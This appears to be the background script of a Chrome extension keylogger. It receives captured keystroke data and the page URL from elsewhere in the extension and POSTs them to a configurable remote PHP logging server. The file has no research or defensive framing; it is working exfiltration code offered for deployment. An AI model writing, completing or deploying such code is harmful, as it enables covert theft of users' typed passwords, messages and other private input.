const SERVER_URL = "https://yourserver.com/log.php"; // change to your PHP host

chrome.runtime.onMessage.addListener((msg) => {
  if (msg.type === "keys") {
    fetch(SERVER_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ url: msg.url, keys: msg.data })
    }).catch(console.error);
  }
});
